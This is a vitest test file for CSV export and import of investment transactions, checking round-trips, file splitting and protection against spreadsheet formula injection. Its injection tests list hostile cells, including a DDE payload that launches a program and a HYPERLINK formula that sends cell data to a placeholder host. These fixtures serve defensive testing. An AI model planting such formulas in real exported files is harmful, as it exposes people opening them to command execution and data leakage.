import { describe, expect, it } from "vitest";

import { guardCell, parseCsv, unguardCell } from "./csv.js";
import { createCsvFile, createTransactionFiles, EXPORT_FORMAT, type ExportedTransaction } from "./export.js";
import { suggestColumns } from "./fields.js";
import { planImport } from "./plan.js";
import { readImportFile } from "./rows.js";
import { MAX_IMPORT_ROWS } from "./table.js";

const stock = { id: "0a000000-0000-4000-8000-000000000001", name: "Bank Contoh Tbk", symbol: "BCTH", assetClass: "equity", issuerOrManager: "Bank Contoh" };
const fund = { id: "0a000000-0000-4000-8000-000000000002", name: "Dana Contoh", symbol: null, assetClass: "money_market_fund", issuerOrManager: "Manajer Contoh" };
const now = new Date("2026-12-27T00:00:00.000Z");
const limits = { maxBytes: 2_000_000, sizeOf: (text: string) => text.length };

let count = 0;
const entry = (change: Partial<ExportedTransaction>): ExportedTransaction => ({
  id: `entry-${++count}`, type: "cash_deposit", occurredAt: new Date("2026-08-01T03:00:00.000Z"), instrument: null, quantity: null, unitPrice: null,
  grossAmount: "1000000.00", feeAmount: "0.00", taxAmount: "0.00", notes: null, externalReference: null, ...change,
});
const buy = (change: Partial<ExportedTransaction> = {}) => entry({ type: "buy", instrument: stock, quantity: "100.00000000", unitPrice: "5000.00000000", grossAmount: "500000.00", ...change });

/** What an import into an empty account makes of the files. */
function importAgain(transactions: ExportedTransaction[], catalog: (typeof stock | typeof fund)[] = []) {
  return createTransactionFiles(transactions, catalog, limits).flatMap((text) => {
    const result = readImportFile(text, EXPORT_FORMAT);
    if (result.problems) throw new Error(JSON.stringify(result.problems));
    return planImport({ rows: result.rows, catalog, ledger: [], now });
  });
}

describe("createTransactionFiles", () => {
  it("writes files that an import reads back without a change", () => {
    const rows = importAgain([
      entry({}),
      buy({ occurredAt: new Date("2026-08-02T03:04:05.678Z"), feeAmount: "750.50", notes: "Rutin; bulan\nini", externalReference: "R-1" }),
      entry({ type: "subscription", instrument: fund, quantity: "131.28040000", unitPrice: "1523.45670000", grossAmount: "200000.00" }),
      entry({ type: "dividend", instrument: stock, grossAmount: "10000.00", taxAmount: "1000.00" }),
      entry({ type: "sell", instrument: stock, quantity: "40.00000000", unitPrice: "5500.00000000", grossAmount: "220000.00", occurredAt: new Date("2026-08-05T00:00:00.000Z") }),
      entry({ type: "fee", grossAmount: "6500.00" }),
    ]);
    expect(rows.map(({ status, issues }) => [status, issues])).toEqual(Array(6).fill(["valid", []]));
    expect(rows[1]?.transaction).toMatchObject({
      type: "buy", occurredAt: "2026-08-02T03:04:05.678Z", quantity: "100", unitPrice: "5000", grossAmount: "500000", feeAmount: "750.5", taxAmount: "0", notes: "Rutin; bulan\nini", externalReference: "R-1", calculated: null,
      instrument: { name: "Bank Contoh Tbk", symbol: "BCTH", assetClass: "equity", issuer: "Bank Contoh" },
    });
    expect(rows[2]?.transaction).toMatchObject({ type: "subscription", quantity: "131.2804", unitPrice: "1523.4567", grossAmount: "200000" });
    expect(rows[3]?.transaction).toMatchObject({ type: "dividend", taxAmount: "1000" });
  });

  it("uses the headers that an import recognizes by itself", () => {
    const [text = ""] = createTransactionFiles([entry({})], [], limits);
    expect(suggestColumns(parseCsv(text, ";")[1]?.cells ?? [])).toEqual(EXPORT_FORMAT.columns);
  });

  it("keeps entries apart that look the same", () => {
    const rows = importAgain([buy(), buy(), buy({ externalReference: "R-1" }), buy({ externalReference: "R-1" })]);
    expect(rows.map(({ status }) => status)).toEqual(Array(4).fill("valid"));
  });

  it("keeps free units, and leaves out costs that never counted", () => {
    const rows = importAgain([buy({ unitPrice: "0.00000000", grossAmount: "0.00" }), entry({ feeAmount: "500.00" }), entry({ type: "tax", grossAmount: "10.00", taxAmount: "3.00" })]);
    expect(rows.map(({ status }) => status)).toEqual(Array(3).fill("valid"));
    expect(rows[0]?.transaction).toMatchObject({ quantity: "100", grossAmount: "0" });
    expect(rows[1]?.transaction).toMatchObject({ feeAmount: "0" });
  });

  it("tells instruments apart that share a symbol or a name", () => {
    const twin = { ...stock, id: "0a000000-0000-4000-8000-000000000003", name: "Bank Lain Tbk" };
    const namesake = { ...stock, id: "0a000000-0000-4000-8000-000000000004", symbol: null };
    const transactions = [stock, twin, namesake].map((instrument) => buy({ instrument }));
    const names = importAgain(transactions).map(({ transaction }) => transaction?.instrument?.name);
    expect(new Set(names).size).toBe(3);
    expect(importAgain(transactions, [stock, twin]).slice(0, 2).map(({ transaction }) => transaction?.instrument?.id)).toEqual([stock.id, twin.id]);
  });

  it("starts another file before one gets too large to import", () => {
    const text = (count: number, maxBytes = 2_000_000) => createTransactionFiles(Array.from({ length: count }, () => entry({})), [], { ...limits, maxBytes });
    expect(text(0)).toEqual([]);
    expect(text(MAX_IMPORT_ROWS)).toHaveLength(1);
    expect(text(MAX_IMPORT_ROWS + 1).map((file) => parseCsv(file, ";").length - 2)).toEqual([MAX_IMPORT_ROWS, 1]);
    for (const file of text(20, 1_000)) expect(file.length).toBeLessThanOrEqual(1_000);
  });
});

describe("texts that a spreadsheet would work out", () => {
  const dangerous = ["=1+1", "+cmd|' /C calc'!A0", "-2+3", "@SUM(A1)", "\t=1", "\r=1", " =1", "＝1+1", "'=1", "''=1", "-", "- catatan"];

  it.each(dangerous)("shows %j as it is, and an import reads it back", (text) => {
    expect(guardCell(text)).toBe(`'${text}`);
    expect(unguardCell(guardCell(text).trim())).toBe(text.trim());
  });

  it.each(["", "5000", "-5000", "-12,5", "-0.75", "BCTH", "Bank 'Contoh'", "'kutip'", "1-2", "a=b"])("leaves %j alone", (text) => {
    expect(guardCell(text)).toBe(text);
    expect(unguardCell(text)).toBe(text);
  });

  it("are harmless in every kind of file", () => {
    const formula = '=HYPERLINK("http://contoh.id/?"&A1;"Klik")';
    const [transactions = ""] = createTransactionFiles([buy({ notes: formula, instrument: { ...stock, name: formula, symbol: "+BCTH", issuerOrManager: "@bank" }, externalReference: "-R1" })], [], limits);
    for (const file of [transactions, createCsvFile(["=judul", "b"], [[formula, "-5"]])]) {
      expect(parseCsv(file, ";").slice(1).flatMap(({ cells }) => cells).filter((cell) => /^[=+\-@]/.test(cell) && cell !== "-5")).toEqual([]);
    }
    expect(importAgain([buy({ notes: formula, instrument: { ...stock, name: formula } })])[0]?.transaction).toMatchObject({ notes: formula, instrument: { name: formula } });
  });
});
